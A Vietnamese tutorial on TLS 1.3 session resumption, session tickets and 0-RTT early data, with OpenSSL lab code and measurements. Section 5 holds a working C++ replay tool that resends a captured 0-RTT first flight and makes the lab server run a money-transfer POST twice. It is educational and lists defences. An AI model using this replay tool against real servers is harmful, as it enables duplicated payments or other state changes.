# Nối lại phiên TLS (TLS session resumption)

> Đọc sau [handshake.md](../handshake/handshake.md) và [key-schedule.md](../key-schedule/key-schedule.md). Handshake đầy đủ tốn một RTT, một chữ ký của server và các phép kiểm chuỗi chứng chỉ ở client. Note này nói kết nối sau tới cùng server bớt được phần nào: session ticket, handshake nối lại bằng PSK, dữ liệu 0-RTT đi ngay trong gói đầu, và cái giá của 0-RTT là tấn công replay.
>
> Điều đáng ngạc nhiên nhất: kẻ đứng ở router không có khóa nào, chỉ chép lại byte của một kết nối 0-RTT rồi gửi lại, vậy mà server thực hiện lệnh chuyển tiền thêm một lần (mục 5).
>
> Số đo lấy trên Ubuntu 22.04, kernel 6.8, OpenSSL 3.0.2, g++ 11.4 và Wireshark 3.6. Các lab chạy trong network namespace và không cần root. Lệnh `tc` trong lab tự nạp module `sch_netem` nếu kernel chưa nạp ([sch_api.c dòng 1266-1278](https://github.com/torvalds/linux/blob/v6.8/net/sched/sch_api.c#L1266-L1278)).

## 1. Ý chính cần nắm

> Sau handshake, server gửi cho client một session ticket. Lần sau, client đưa ticket đó trong ClientHello, và hai bên dùng một khóa chung sinh từ phiên cũ (PSK) thay cho chứng chỉ. Server không gửi chứng chỉ, không ký, nhưng handshake vẫn tốn một RTT. Nếu ticket cho phép, client gửi luôn request trong gói đầu (0-RTT) và nhận trang sớm hơn một RTT. Khóa của dữ liệu 0-RTT không có phần nào do server góp, nên kẻ ở giữa gửi lại được nó: server phải tự chống replay, và chỉ request an toàn mới nên đi bằng 0-RTT.

- **Là gì**: cơ chế của TLS 1.3 (RFC 8446 mục 2.2, 2.3 và 4.6.1) để kết nối sau dùng lại bí mật của kết nối trước.
- **Để làm gì**: bớt CPU và byte của handshake, và với 0-RTT thì bớt một RTT cho request đầu tiên.
- **Vì sao cần hiểu**: bật 0-RTT mà không hiểu replay là để request bị thực hiện hai lần. Quản lý khóa của ticket sai cách thì lộ một khóa là lộ mọi phiên.

## 2. Session ticket

Sau handshake, server gửi một hay nhiều thông điệp NewSessionTicket, mã hóa bằng khóa ứng dụng ([handshake.md](../handshake/handshake.md) mục 2). OpenSSL gửi hai ticket sau một handshake đầy đủ, như frame 10 và 11 ở [tls.md](../tls.md) mục 3, và một ticket sau một lần nối lại. Mỗi ticket gồm các trường sau, với giá trị lấy từ hình ở mục 3:

<div align="center">

| Trường | Giá trị trong lab | Ý nghĩa |
|:---|:---|:---|
| `ticket_lifetime` | 7200 giây | Thời gian client được giữ ticket, mặc định của OpenSSL; RFC cấm quá 7 ngày |
| `ticket_age_add` | 1126052009 | Số ngẫu nhiên client cộng vào tuổi ticket trước khi gửi lại, để người ngoài không đọc được tuổi đó |
| `ticket_nonce` | `0000000000000000` | Khác nhau giữa các ticket của cùng một kết nối |
| `ticket` | 32 byte | Thứ client gửi lại nguyên văn; chỉ server hiểu nội dung |
| `early_data` | 16384 byte | Có extension này thì ticket cho phép 0-RTT, tối đa chừng ấy byte |

</div>

Client không nhận PSK từ server. Hai bên tự tính nó từ resumption master secret của kết nối hiện tại ([key-schedule.md](../key-schedule/key-schedule.md) mục 7.1) và nonce của ticket:

$$
\mathrm{PSK} = \mathrm{HKDFExpandLabel}(\mathrm{resumption\_master\_secret}, \texttt{"resumption"}, \mathrm{ticket\_nonce}, \mathrm{Hash.length})
$$

Vì nonce khác nhau, mỗi ticket ứng với một PSK riêng. Server có hai cách nhớ PSK đó:

<div align="center">

| Kiểu ticket | Ticket chứa gì | Server giữ gì | Hệ quả |
|:---|:---|:---|:---|
| Stateless | Trạng thái phiên, gồm cả PSK, mã hóa bằng khóa của server (ticket key) | Chỉ ticket key | Nhiều server dùng chung ticket key là nối lại được ở server nào cũng được |
| Stateful | Khóa tra cứu, như 32 byte trong lab | Bảng các phiên | Biết được ticket nào đã dùng, nên chống được replay (mục 5) |

</div>

Ticket key của kiểu stateless là bí mật quan trọng nhất của server sau khóa riêng của chứng chỉ. Ai có nó thì giải mã được mọi ticket, lấy được PSK, rồi giải mã dữ liệu 0-RTT đã ghi lại từ trước. Vì vậy ticket key phải được đổi định kỳ, như nginx đọc từ file qua `ssl_session_ticket_key`.

Ticket đi nguyên văn trong ClientHello, là phần bản rõ. Dùng lại một ticket cho hai kết nối thì người quan sát biết hai kết nối đó là của cùng một client. RFC 8446 phụ lục C.4 vì vậy khuyên client dùng mỗi ticket một lần, và server phát đủ ticket cho các kết nối song song.

## 3. Handshake nối lại

Lần sau, client thêm ba extension vào ClientHello:

- **`pre_shared_key`**: ticket làm định danh (identity), tuổi ticket đã cộng `ticket_age_add`, và một binder. Extension này luôn đứng cuối ClientHello.
- **`psk_key_exchange_modes`**: `psk_dhe_ke` nghĩa là vẫn trao đổi khóa ECDHE như handshake đầy đủ, nên khóa của phiên mới không chỉ phụ thuộc PSK. `psk_ke` bỏ ECDHE và mất forward secrecy.
- **`early_data`**, nếu client gửi kèm dữ liệu 0-RTT (mục 4).

Binder là HMAC lên ClientHello, với khóa sinh từ PSK. Nó chứng minh client có PSK, và gắn PSK với đúng ClientHello này:

$$
\begin{aligned}
\mathrm{binder\_key} &= \mathrm{DeriveSecret}(\mathrm{EarlySecret}, \texttt{"res binder"}, \texttt{""}) \\
\mathrm{binder} &= \mathrm{HMAC}(\mathrm{HKDFExpandLabel}(\mathrm{binder\_key}, \texttt{"finished"}, \texttt{""}, \mathrm{Hash.length}), \mathrm{Hash}(\text{ClientHello up to the binders}))
\end{aligned}
$$

Server giải ticket, tính lại PSK và binder. Khớp thì nó chọn PSK trong ServerHello rồi bỏ qua Certificate và CertificateVerify. Hai bên vẫn trao đổi Finished như thường.

Lab dưới đây dùng `early`, một HTTPS server nhỏ viết bằng OpenSSL, vì `openssl s_server` không cho dùng `-early_data` cùng chế độ phục vụ HTTP. Server in một dòng cho mỗi kết nối: phiên mới hay nối lại, dữ liệu 0-RTT, handshake có xong không, và request tới lúc nào kể từ khi nhận kết nối TCP. Laptop kết nối ba lần bằng `openssl s_client`, mỗi lần giữ ticket mới nhất. Lần đầu là handshake đầy đủ, lần hai nối lại phiên, lần ba nối lại và gửi một POST bằng 0-RTT. Lab dùng `office.sh`, `capture` của [tls.md](../tls.md) mục 3 và `tlsnet.sh` của [handshake.md](../handshake/handshake.md) mục 3.

<details>
<summary>Code</summary>

```cpp
// A small HTTPS server for the labs that accepts TLS 1.3 early data (0-RTT).
// It answers every request with a short page and prints one line per
// connection: new or resumed session, what happened to early data, whether
// the handshake finished, and the request with the time since the TCP
// connection was accepted. OpenSSL protects early data against replay by
// letting each session ticket be used once; --no-anti-replay turns that off.
//   g++ -std=c++17 -O2 -Wall -Wextra early.cpp -o early -lssl -lcrypto
//   ./early www.pem www.key issuing.pem [--no-anti-replay]
#include <openssl/ssl.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <sys/socket.h>
#include <unistd.h>
#include <chrono>
#include <cstdio>
#include <string>

static bool complete(const std::string& r) {          // headers, then Content-Length bytes of body
    size_t end = r.find("\r\n\r\n");
    if (end == std::string::npos) return false;
    size_t field = r.find("Content-Length: ");
    size_t body = field < end ? std::stoul(r.substr(field + 16)) : 0;
    return r.size() >= end + 4 + body;
}

static std::string summary(const std::string& r) {     // the request line and the body
    if (r.empty()) return "no request";
    std::string body = r.substr(r.find("\r\n\r\n") + 4);
    return r.substr(0, r.find("\r\n")) + (body.empty() ? "" : " " + body);
}

int main(int argc, char** argv) {
    if (argc < 4) return 1;
    SSL_CTX* ctx = SSL_CTX_new(TLS_server_method());
    SSL_CTX_set_min_proto_version(ctx, TLS1_3_VERSION);
    SSL_CTX_use_certificate_file(ctx, argv[1], SSL_FILETYPE_PEM);
    SSL_CTX_use_PrivateKey_file(ctx, argv[2], SSL_FILETYPE_PEM);
    FILE* chain = fopen(argv[3], "r");
    SSL_CTX_add1_chain_cert(ctx, PEM_read_X509(chain, nullptr, nullptr, nullptr));
    fclose(chain);
    SSL_CTX_set_max_early_data(ctx, 16384);           // advertised in every ticket
    if (argc > 4 && std::string(argv[4]) == "--no-anti-replay") SSL_CTX_set_options(ctx, SSL_OP_NO_ANTI_REPLAY);

    int listener = socket(AF_INET, SOCK_STREAM, 0), one = 1;
    setsockopt(listener, SOL_SOCKET, SO_REUSEADDR, &one, sizeof one);
    sockaddr_in addr{};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(443);
    bind(listener, reinterpret_cast<sockaddr*>(&addr), sizeof addr);
    listen(listener, 16);
    const std::string page = "HTTP/1.1 200 OK\r\nContent-Length: 5\r\nConnection: close\r\n\r\ndone\n";
    for (int n = 1;; n++) {
        int fd = accept(listener, nullptr, nullptr);
        auto start = std::chrono::steady_clock::now();
        setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof one);   // as web servers do: no Nagle delay
        SSL* ssl = SSL_new(ctx);
        SSL_set_fd(ssl, fd);
        std::string request;
        double at = 0;
        const char* where = "after the handshake";
        char buf[4096];
        size_t got = 0, sent = 0;
        // Early data first. SSL_read_early_data runs the handshake up to the
        // point where early data can arrive, and returns it as it comes.
        for (int r = 0; r != SSL_READ_EARLY_DATA_FINISH;) {
            r = SSL_read_early_data(ssl, buf, sizeof buf, &got);
            if (r == SSL_READ_EARLY_DATA_ERROR) break;
            request.append(buf, got);
            if (got && complete(request) && !at) {    // answer at once, before the client's Finished
                at = std::chrono::duration<double, std::milli>(std::chrono::steady_clock::now() - start).count();
                where = "in early data";
                SSL_write_early_data(ssl, page.data(), page.size(), &sent);
            }
        }
        bool finished = SSL_do_handshake(ssl) == 1;
        while (finished && !complete(request)) {      // no early data: read the request the usual way
            int r = SSL_read(ssl, buf, sizeof buf);
            if (r <= 0) break;
            request.append(buf, r);
        }
        if (finished && !at && complete(request)) {
            at = std::chrono::duration<double, std::milli>(std::chrono::steady_clock::now() - start).count();
            SSL_write(ssl, page.data(), page.size());
        }
        const char* early[] = {"not sent", "rejected", "accepted"};
        printf("conn %d  %-7s  early data %-8s  handshake %-12s  %s", n, SSL_session_reused(ssl) ? "resumed" : "new",
               early[SSL_get_early_data_status(ssl)], finished ? "finished" : "not finished", summary(request).c_str());
        if (at) printf(", %s at %.1f ms", where, at);
        printf("\n");
        fflush(stdout);
        if (finished) SSL_shutdown(ssl);
        SSL_free(ssl);
        close(fd);
    }
}
```

```bash
#!/bin/bash
# The network of office.sh with the TLS of tlsnet.sh. The web server runs
# early, the HTTPS server with 0-RTT. The laptop connects three times with
# openssl s_client and keeps the newest ticket each time: a full handshake
# with a GET, a resumed handshake with a GET, and a resumed handshake with a
# POST in early data. Each line of the laptop sums up what s_client printed;
# the last lines are the log of the server. The laptop's frames go to
# resume.pcap, its TLS secrets to resume.keys. Needs no root:
#   unshare --user --map-root-user --net --mount bash resume.sh
. ./office.sh
. ./tlsnet.sh
printf 'GET /index.html HTTP/1.1\r\nHost: www.example.net\r\n\r\n' > /run/tls/get.txt
printf 'POST /transfer HTTP/1.1\r\nHost: www.example.net\r\nContent-Length: 18\r\n\r\nto=shop&amount=100' > /run/tls/post.txt
: > resume.keys
connect() {                                   # connect NAME S_CLIENT_OPTIONS: one connection of the laptop
    local out=$(ip netns exec laptop openssl s_client -connect 198.51.100.10:443 -servername www.example.net \
        -CAfile /run/tls/root.pem -keylogfile resume.keys "${@:2}" 2>&1)
    printf '%-8s %-7s session, handshake read %4d and wrote %3d bytes, early data %-8s  %s\n' "$1" \
        $(sed -n 's/^\(New\|Reused\), .*/\1/p' <<< "$out") \
        $(sed -n 's/^SSL handshake has read \([0-9]*\) bytes and written \([0-9]*\) bytes/\1 \2/p' <<< "$out") \
        "$(sed -n 's/^Early data was //p' <<< "$out")" "$(grep -m1 '^HTTP/' <<< "$out" | tr -d '\r')"
}
ip netns exec web ./early /run/tls/www.pem /run/tls/www.key /run/tls/issuing.pem > /run/tls/early.log &
until ip netns exec web ss -ltn | grep -q ':443 '; do sleep 0.05; done
./capture laptop:eth0 1500 resume.pcap & capture=$!
sleep 0.2
(cat /run/tls/get.txt; sleep 0.3) | connect full -sess_out /run/tls/s1.pem
(cat /run/tls/get.txt; sleep 0.3) | connect resumed -sess_in /run/tls/s1.pem -sess_out /run/tls/s2.pem
sleep 0.3 | connect 0-RTT -sess_in /run/tls/s2.pem -early_data /run/tls/post.txt
wait $capture
echo "== log of the server"
cat /run/tls/early.log
```

</details>

<details>
<summary>Output</summary>

```bash
g++ -std=c++17 -O2 -Wall -Wextra early.cpp -o early -lssl -lcrypto
unshare --user --map-root-user --net --mount bash resume.sh
# -> full     New     session, handshake read 1386 and wrote 397 bytes, early data not sent  HTTP/1.1 200 OK
# -> resumed  Reused  session, handshake read  241 and wrote 492 bytes, early data not sent  HTTP/1.1 200 OK
# -> 0-RTT    Reused  session, handshake read  245 and wrote 632 bytes, early data accepted  HTTP/1.1 200 OK
# -> == log of the server
# -> conn 1  new      early data not sent  handshake finished      GET /index.html HTTP/1.1, after the handshake at 24.3 ms
# -> conn 2  resumed  early data not sent  handshake finished      GET /index.html HTTP/1.1, after the handshake at 21.4 ms
# -> conn 3  resumed  early data accepted  handshake finished      POST /transfer HTTP/1.1 to=shop&amount=100, in early data at 0.9 ms
```

</details>

Hình dưới là ticket của kết nối thứ hai và ClientHello của kết nối thứ ba, giải mã bằng key log của s_client:

<p align="center">
  <img src="images/resume_ticket.svg" alt="Hai khung chi tiết Wireshark. Frame 29, New Session Ticket của kết nối thứ hai: Session Ticket Lifetime Hint 7200 seconds; Age Add 1126052009; Nonce 0000000000000000; Session Ticket Length 32; Session Ticket 32d85797...; extension early_data với Maximum Early Data Size 16384. Frame 40, Client Hello và early data của kết nối thứ ba: các extension supported_versions, psk_key_exchange_modes là psk_dhe_ke, key_share, early_data rỗng, pre_shared_key với PSK Identity 32 byte đúng bằng 32d85797..., Obfuscated Ticket Age 1126052009, PSK Binders length 49; sau đó là record Change Cipher Spec và record Application Data; Wireshark giải mã ra POST /transfer HTTP/1.1, response ở frame 44, Data 18 byte">
</p>

- **Kết nối nối lại nhận 241 byte thay vì 1386.** Server không gửi Certificate và CertificateVerify, chỉ còn ServerHello, EncryptedExtensions và Finished.
- **Request tới server sớm hơn 2.9 ms.** Log của server ghi 21.4 ms thay vì 24.3 ms. Server không phải ký, client không phải kiểm chữ ký của chuỗi chứng chỉ và của CertificateVerify, là phần đắt nhất ở [handshake.md](../handshake/handshake.md) mục 6.
- **Số RTT không đổi.** Handshake nối lại vẫn là một RTT, nên trang vẫn về sau ba RTT như ở hình mục 4. Ở TLS 1.2, nối lại phiên bớt được một RTT vì handshake đầy đủ cần hai. TLS 1.3 đã làm handshake đầy đủ trong một RTT, nên chỉ 0-RTT mới bớt thêm.
- **Ticket của kết nối trước là identity của kết nối sau.** 32 byte ở frame 29 xuất hiện lại nguyên văn ở frame 40.
- **Tuổi ticket là 0.** Obfuscated Ticket Age bằng đúng Age Add: OpenSSL 3.0 tính tuổi ticket theo giây, mà kết nối sau tới chưa đầy một giây sau đó. Server so tuổi này với lúc nó phát ticket để loại ticket đã quá cũ.
- **ClientHello vẫn có key_share.** `psk_dhe_ke` nghĩa là mỗi kết nối nối lại vẫn tính một ECDHE, rẻ hơn nhiều so với chữ ký.

## 4. Dữ liệu 0-RTT

Với 0-RTT, client gửi request ngay sau ClientHello, trước khi nghe gì từ server. Khóa của dữ liệu đó sinh từ PSK và ClientHello ([key-schedule.md](../key-schedule/key-schedule.md) mục 7.3):

$$
\mathrm{client\_early\_traffic\_secret} = \mathrm{DeriveSecret}(\mathrm{EarlySecret}, \texttt{"c e traffic"}, \mathrm{ClientHello})
$$

Key log ghi secret này với nhãn `CLIENT_EARLY_TRAFFIC_SECRET`. Server nhận dữ liệu, giải mã bằng cùng khóa, và có thể trả lời ngay sau Finished của nó, trước khi nhận Finished của client. Dữ liệu trả lời sớm như vậy gọi là 0.5-RTT. Client báo hết dữ liệu 0-RTT bằng thông điệp EndOfEarlyData, rồi gửi Finished.

Hình dưới là kết nối thứ hai và thứ ba của lab ở mục 3, đo ở laptop:

<p align="center">
  <img src="images/resume_flights.svg" alt="Hai sơ đồ thời gian, laptop bên trái, web server bên phải, trục dọc từ 0 tới 70 ms. Nối lại phiên 1-RTT: SYN, SYN-ACK, frame 23 ClientHello cộng PSK ở khoảng 20 ms; frame 25 ServerHello, EE, Finished về laptop ở khoảng 41 ms; frame 27 Finished và 28 GET; frame 29 NewSessionTicket và 30 200 OK về ở 61.6 ms. Nối lại phiên với 0-RTT: SYN, SYN-ACK, frame 40 ClientHello cộng PSK và POST trong cùng một segment ở khoảng 20 ms; frame 42 ServerHello, EE, Finished và frame 44 200 OK về laptop ở 41.1 ms; sau đó laptop mới gửi frame 46 EndOfEarlyData, Finished; frame 47 NewSessionTicket. ACK thuần vẽ nét đứt">
</p>

- **Trang về sớm hơn đúng một RTT.** 41.1 ms với 0-RTT, 61.6 ms khi nối lại thường. POST đi cùng segment với ClientHello, frame 40 dài 532 byte, nên server có request ngay khi nhận kết nối: log ghi 0.9 ms thay vì 21.4 ms.
- **Server trả lời trước khi handshake xong.** Response ở frame 44 về laptop trước cả lúc laptop gửi Finished ở frame 46. Server phải tắt Nagle (`TCP_NODELAY`), như `early` và các web server làm, để response đi ngay sau Finished của nó.
- **Lượng dữ liệu bị giới hạn.** Client chỉ được gửi tối đa số byte ghi trong ticket, ở đây 16384. Server cũng có quyền từ chối 0-RTT, ví dụ khi không nhận ra ticket. Khi đó client gửi lại dữ liệu sau handshake, mất một RTT như thường.

Dữ liệu 0-RTT yếu hơn dữ liệu sau handshake ở hai điểm. Khóa của nó chỉ sinh từ PSK, nên lộ ticket key ở mục 2 là lộ dữ liệu 0-RTT, kể cả với `psk_dhe_ke`. Và server nhận nó trước khi có bằng chứng nào rằng bên kia là client thật, nên nó gửi lại được (mục 5).

## 5. Tấn công replay

Khóa của dữ liệu sau handshake phụ thuộc cả random và key_share của server. Một ClientHello gửi lại sẽ gặp random và key_share mới, ra khóa mới, nên kẻ gửi lại không làm gì được. Khóa 0-RTT thì chỉ phụ thuộc PSK và ClientHello. Gửi lại đúng các byte đó cho server, server sẽ tính ra đúng khóa cũ, binder vẫn khớp, và dữ liệu giải mã được như lần đầu (RFC 8446 mục 8).

Lab dưới đây đặt kẻ tấn công ở router. Laptop lấy một ticket bằng một handshake đầy đủ, rồi gửi POST chuyển tiền bằng 0-RTT. Router chép kết nối thứ hai vào `stolen.pcap`, rồi chương trình `replay` lấy các byte laptop gửi trước khi server trả lời và gửi lại trên một kết nối TCP mới. `replay` không có khóa nào. Lab chạy hai lần: với server `early` mặc định, bật anti-replay của OpenSSL, rồi với `--no-anti-replay`.

<details>
<summary>Code</summary>

```cpp
// Replay the first flight of a TLS client, as an attacker on the path can:
// take from a capture the bytes the client sent to port 443 before the
// server answered, and send them again on a new TCP connection. The program
// has no key and decrypts nothing. It prints the records it sends, then how
// many bytes the server sends back before one second of silence.
//   g++ -std=c++17 -O2 -Wall -Wextra replay.cpp -o replay
//   ./replay stolen.pcap 198.51.100.10
#include <arpa/inet.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <unistd.h>
#include <cstdio>
#include <fstream>
#include <iterator>
#include <vector>

int main(int argc, char** argv) {
    if (argc != 3) return 1;
    std::ifstream in(argv[1], std::ios::binary);
    std::vector<unsigned char> pcap((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>()), flight;
    for (size_t pos = 24; pos + 16 <= pcap.size();) {  // pcap file header, then one header per frame
        size_t caplen = pcap[pos + 8] | pcap[pos + 9] << 8 | pcap[pos + 10] << 16 | pcap[pos + 11] << 24;
        const unsigned char* ip = &pcap[pos + 16 + 14];
        pos += 16 + caplen;
        const unsigned char* tcp = ip + (ip[0] & 15) * 4;
        const unsigned char* data = tcp + (tcp[12] >> 4) * 4;
        const unsigned char* end = ip + (ip[2] << 8 | ip[3]);
        if (ip[9] != 6 || data == end) continue;      // not TCP, or no payload
        if ((tcp[0] << 8 | tcp[1]) == 443) break;     // the server answered: the first flight is over
        flight.insert(flight.end(), data, end);
    }
    for (size_t p = 0; p + 5 <= flight.size(); p += 5 + (flight[p + 3] << 8 | flight[p + 4]))
        printf("send record type %d, %d bytes\n", flight[p], flight[p + 3] << 8 | flight[p + 4]);

    int fd = socket(AF_INET, SOCK_STREAM, 0);
    sockaddr_in addr{};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(443);
    inet_pton(AF_INET, argv[2], &addr.sin_addr);
    if (connect(fd, reinterpret_cast<sockaddr*>(&addr), sizeof addr) != 0) return 1;
    send(fd, flight.data(), flight.size(), 0);
    timeval wait{1, 0};
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &wait, sizeof wait);
    size_t total = 0;
    char buf[4096];
    for (ssize_t n; (n = recv(fd, buf, sizeof buf, 0)) > 0;) total += n;
    printf("the server sent back %zu bytes; the attacker cannot read them and closes\n", total);
    close(fd);
}
```

```bash
#!/bin/bash
# The network of office.sh with the TLS of tlsnet.sh. The web server runs
# early. The laptop makes a full handshake to get a ticket, then sends a POST
# in early data with that ticket. An attacker on the router captures this
# second connection and replays its first flight with replay. All this twice:
# with the anti-replay protection of OpenSSL, then without. Needs no root:
#   unshare --user --map-root-user --net --mount bash replay.sh
. ./office.sh
. ./tlsnet.sh
printf 'GET /index.html HTTP/1.1\r\nHost: www.example.net\r\n\r\n' > /run/tls/get.txt
printf 'POST /transfer HTTP/1.1\r\nHost: www.example.net\r\nContent-Length: 18\r\n\r\nto=shop&amount=100' > /run/tls/post.txt
laptop() { ip netns exec laptop openssl s_client -connect 198.51.100.10:443 -servername www.example.net \
    -CAfile /run/tls/root.pem "$@" > /dev/null 2>&1; }
for option in "" --no-anti-replay; do
    echo "== server: early ${option:-(anti-replay on)}"
    ip netns exec web ./early /run/tls/www.pem /run/tls/www.key /run/tls/issuing.pem $option > /run/tls/early.log &
    server=$!
    until ip netns exec web ss -ltn | grep -q ':443 '; do sleep 0.05; done
    (cat /run/tls/get.txt; sleep 0.3) | laptop -sess_out /run/tls/ticket.pem
    ./capture router:eth1 600 stolen.pcap & capture=$!
    sleep 0.2
    sleep 0.3 | laptop -sess_in /run/tls/ticket.pem -early_data /run/tls/post.txt
    wait $capture
    ip netns exec router ./replay stolen.pcap 198.51.100.10
    sleep 0.2                                 # let the server log the replayed connection
    kill $server
    wait $server || true
    cat /run/tls/early.log
done
```

</details>

<details>
<summary>Output</summary>

```bash
g++ -std=c++17 -O2 -Wall -Wextra replay.cpp -o replay
unshare --user --map-root-user --net --mount bash replay.sh
# -> == server: early (anti-replay on)
# -> send record type 22, 411 bytes
# -> send record type 20, 1 bytes
# -> send record type 23, 105 bytes
# -> the server sent back 1387 bytes; the attacker cannot read them and closes
# -> conn 1  new      early data not sent  handshake finished      GET /index.html HTTP/1.1, after the handshake at 23.1 ms
# -> conn 2  resumed  early data accepted  handshake finished      POST /transfer HTTP/1.1 to=shop&amount=100, in early data at 1.0 ms
# -> conn 3  new      early data rejected  handshake not finished  no request
# -> == server: early --no-anti-replay
# -> send record type 22, 587 bytes
# -> send record type 20, 1 bytes
# -> send record type 23, 105 bytes
# -> the server sent back 329 bytes; the attacker cannot read them and closes
# -> conn 1  new      early data not sent  handshake finished      GET /index.html HTTP/1.1, after the handshake at 23.3 ms
# -> conn 2  resumed  early data accepted  handshake finished      POST /transfer HTTP/1.1 to=shop&amount=100, in early data at 0.9 ms
# -> conn 3  resumed  early data accepted  handshake not finished  POST /transfer HTTP/1.1 to=shop&amount=100, in early data at 0.5 ms
```

</details>

- **Không có anti-replay, request chạy hai lần.** Kết nối 3 là bản gửi lại: server nhận PSK, nhận dữ liệu 0-RTT, và chạy POST `to=shop&amount=100` lần thứ hai. Handshake của nó không bao giờ xong vì kẻ tấn công không có khóa để gửi Finished. Nhưng server đã làm việc trước lúc đó.
- **Anti-replay biến ticket thành loại dùng một lần.** OpenSSL bật nó khi server nhận 0-RTT. Phiên được giữ trong cache của server và bị xóa ở lần dùng đầu. Bản gửi lại mang một ticket đã dùng, nên server bỏ PSK, làm handshake đầy đủ, gửi lại 1387 byte gồm cả chứng chỉ, và từ chối dữ liệu 0-RTT.
- **Hai kiểu ticket thấy được trên dây.** Với anti-replay, ticket chỉ là khóa tra cứu 32 byte, nên ClientHello dài 411 byte. Không có anti-replay, OpenSSL dùng ticket stateless chứa cả trạng thái phiên, nên ClientHello dài 587 byte.

Chống replay ở tầng TLS khó khi có nhiều server. Ticket dùng một lần cần mọi server nhận ticket đó chung một bảng phiên. nginx vì vậy tắt anti-replay của OpenSSL khi bật `ssl_early_data`, và tài liệu của nó nói rõ request trong early data có thể bị replay. Các cách chống ở RFC 8446 mục 8 đều có giới hạn:

<div align="center">

| Cách | Làm gì | Giới hạn |
|:---|:---|:---|
| Ticket dùng một lần | Xóa phiên ở lần dùng đầu, như OpenSSL | Cần trạng thái chung giữa mọi server |
| Ghi lại ClientHello | Nhớ các binder đã gặp trong một khoảng thời gian | Cũng cần trạng thái chung, và tốn bộ nhớ |
| Kiểm độ tươi | Từ chối ClientHello có tuổi ticket lệch xa thời gian thật | Chỉ thu hẹp khoảng thời gian gửi lại được |
| Chỉ nhận request an toàn | Ứng dụng chỉ chạy GET không đổi trạng thái trong 0-RTT | Phải biết request nào đến từ 0-RTT |

</div>

Cách cuối là cách luôn cần có. RFC 8470 cho HTTP một quy ước: proxy chuyển request 0-RTT kèm header `Early-Data: 1`, và server trả `425 Too Early` cho request không an toàn, để client gửi lại sau handshake. nginx đưa thông tin này ra qua biến `$ssl_early_data`.

## 6. Sai lầm thường gặp

1. **Cho mọi request đi bằng 0-RTT.** POST, thanh toán hay thao tác đổi trạng thái có thể bị chạy lại (mục 5).
2. **Tin rằng server đã tự chống replay.** nginx tắt anti-replay của OpenSSL, và nhiều server sau một load balancer không chung bảng phiên (mục 5).
3. **Dùng một ticket key cố định trên mọi server, không bao giờ đổi.** Lộ khóa đó là lộ PSK của mọi phiên và mọi dữ liệu 0-RTT đã ghi lại (mục 2).
4. **Nghĩ nối lại phiên TLS 1.3 bớt một RTT.** Nó chỉ bớt chứng chỉ và chữ ký. Chỉ 0-RTT mới bớt RTT (mục 3, mục 4).
5. **Dùng lại một ticket cho nhiều kết nối.** Ticket đi bản rõ, nên người quan sát nối được các kết nối với nhau (mục 2).
6. **Cho phép `psk_ke` để đỡ một phép ECDHE.** Khóa của cả phiên khi đó chỉ còn phụ thuộc PSK, mất forward secrecy (mục 3).

## 7. Tóm tắt nhanh (cheat sheet)

<div align="center">

| Việc | Lệnh |
|:---|:---|
| Lưu ticket | `openssl s_client -connect host:443 -sess_out s.pem` |
| Nối lại phiên | `openssl s_client -connect host:443 -sess_in s.pem`, in `Reused, TLSv1.3` |
| Gửi dữ liệu 0-RTT | `openssl s_client -connect host:443 -sess_in s.pem -early_data req.txt` |
| Server OpenSSL nhận 0-RTT | `SSL_CTX_set_max_early_data()`, rồi `SSL_read_early_data()` trước handshake |
| Tắt anti-replay của OpenSSL | `SSL_OP_NO_ANTI_REPLAY` |
| Số ticket mỗi kết nối | `SSL_CTX_set_num_tickets()`, mặc định 2 |
| Bật 0-RTT ở nginx | `ssl_early_data on;` cùng `proxy_set_header Early-Data $ssl_early_data;` |
| Lọc NewSessionTicket trong Wireshark | `tls.handshake.type == 4` |

</div>

<div align="center">

| Con số | Giá trị |
|:---|:---|
| Thời hạn ticket | tối đa 7 ngày theo RFC, OpenSSL mặc định 7200 giây |
| Ticket OpenSSL phát | 2 sau handshake đầy đủ, 1 sau khi nối lại |
| Phần handshake bớt được khi nối lại | Certificate và CertificateVerify, ở lab 1386 byte còn 241 byte |
| RTT bớt được | 0 khi nối lại thường, 1 với 0-RTT |
| Nhãn của khóa 0-RTT trong key log | `CLIENT_EARLY_TRAFFIC_SECRET` |

</div>

- Nối lại phiên dùng PSK sinh từ phiên cũ thay cho chứng chỉ.
- 0-RTT bớt một RTT, nhưng dữ liệu của nó gửi lại được.
- Chống replay cần trạng thái chung giữa các server, nên ứng dụng chỉ nên nhận request an toàn qua 0-RTT.

## 8. Nguồn tham khảo

- E. Rescorla, RFC 8446, *The Transport Layer Security (TLS) Protocol Version 1.3*, 2018, mục 2.2 và 2.3 về resumption và 0-RTT, 4.2.11 về `pre_shared_key` và binder, 4.6.1 về NewSessionTicket, mục 8 về replay, phụ lục C.4 về dùng lại ticket. [rfc-editor.org](https://www.rfc-editor.org/rfc/rfc8446)
- M. Thomson, M. Nottingham, W. Tarreau, RFC 8470, *Using Early Data in HTTP*, 2018. [rfc-editor.org](https://www.rfc-editor.org/rfc/rfc8470)
- J. Salowey và cộng sự, RFC 5077, *Transport Layer Security (TLS) Session Resumption without Server-Side State*, 2008, về ticket của TLS 1.2. [rfc-editor.org](https://www.rfc-editor.org/rfc/rfc5077)
- OpenSSL, [SSL_read_early_data(3)](https://www.openssl.org/docs/man3.0/man3/SSL_read_early_data.html) về 0-RTT và replay protection, [SSL_CTX_set_num_tickets(3)](https://www.openssl.org/docs/man3.0/man3/SSL_CTX_set_num_tickets.html), [openssl-s_client(1)](https://www.openssl.org/docs/man3.0/man1/openssl-s_client.html) về `-sess_in`, `-sess_out` và `-early_data`.
- nginx, [`ssl_early_data`](https://nginx.org/en/docs/http/ngx_http_ssl_module.html#ssl_early_data) và [`ssl_session_ticket_key`](https://nginx.org/en/docs/http/ngx_http_ssl_module.html#ssl_session_ticket_key).
- Linux kernel v6.8, mã nguồn. [net/sched/sch_api.c](https://github.com/torvalds/linux/blob/v6.8/net/sched/sch_api.c) về việc `tc` tự nạp module của qdisc.
